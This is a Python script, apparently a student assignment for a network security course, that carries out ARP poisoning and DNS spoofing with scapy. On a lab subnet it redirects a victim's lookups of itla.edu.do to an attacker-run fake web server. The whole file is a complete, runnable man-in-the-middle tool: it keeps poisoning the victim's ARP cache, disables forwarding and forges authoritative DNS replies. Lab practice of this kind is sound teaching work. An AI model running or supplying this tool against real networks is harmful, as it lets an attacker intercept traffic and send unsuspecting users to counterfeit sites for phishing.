#!/usr/bin/env python3
# =============================================================
#  Ataque   : DNS Spoofing / DNS Poisoning
#  Autor    : Jonathan Sencion
#  Matricula : 20250851
#  Materia  : Seguridad de Redes - ITLA
#  Objetivo : Falsear el registro DNS de itla.edu.do para que la
#             victima sea redirigida a un servidor web local del
#             atacante (sitio falso).
#  Tecnica  : ARP poisoning (MitM) + respuestas DNS falsificadas.
# =============================================================
import os
import time
import threading
from scapy.all import (ARP, IP, UDP, DNS, DNSQR, DNSRR,
                       send, arping, sniff)

# -------- Parametros (ajusta a tu red) --------
IFACE    = "eth0"
VICTIMA  = "192.168.10.101"     # IP de la victima (Ubuntu)
GATEWAY  = "192.168.10.1"       # gateway que la victima cree usar
ATACANTE = "192.168.10.50"      # IP del atacante (Kali, servidor web falso)
DOMINIO  = "itla.edu.do"        # dominio a falsear
# ----------------------------------------------


def obtener_mac(ip):
    ans, _ = arping(ip, iface=IFACE, timeout=2, verbose=0)
    return ans[0][1].hwsrc if ans else None


def arp_poison(victima_mac):
    # Le decimos a la victima, de forma continua, que el gateway (.1)
    # esta en la MAC del atacante -> el trafico pasa primero por Kali.
    while True:
        send(ARP(op=2, pdst=VICTIMA, hwdst=victima_mac, psrc=GATEWAY),
             iface=IFACE, verbose=0)
        time.sleep(2)


def dns_spoof(pkt):
    if pkt.haslayer(DNSQR) and DOMINIO in pkt[DNSQR].qname.decode():
        respuesta = (IP(src=pkt[IP].dst, dst=pkt[IP].src) /
                     UDP(sport=53, dport=pkt[UDP].sport) /
                     DNS(id=pkt[DNS].id, qr=1, aa=1, qd=pkt[DNS].qd,
                         an=DNSRR(rrname=pkt[DNSQR].qname, ttl=300,
                                  rdata=ATACANTE)))
        send(respuesta, iface=IFACE, verbose=0)
        print(f"[+] {pkt[IP].src} consulto {pkt[DNSQR].qname.decode()} "
              f"-> respondido {ATACANTE}")


def main():
    print("[*] DNS Spoofing - Jonathan Sencion (20250851)")
    print(f"[*] Falseando {DOMINIO} -> {ATACANTE}")
    # No reenviar: asi la consulta real no llega al DNS legitimo (sin carrera)
    os.system("sysctl -w net.ipv4.ip_forward=0 >/dev/null")
    vmac = obtener_mac(VICTIMA)
    if not vmac:
        print("[!] No se pudo obtener la MAC de la victima. Revisa IP/red.")
        return
    threading.Thread(target=arp_poison, args=(vmac,), daemon=True).start()
    print("[*] ARP poisoning activo. Escuchando consultas DNS... (Ctrl+C para salir)")
    try:
        sniff(iface=IFACE, filter="udp port 53", prn=dns_spoof, store=0)
    except KeyboardInterrupt:
        print("\n[!] Ataque detenido por el usuario.")


if __name__ == "__main__":
    main()
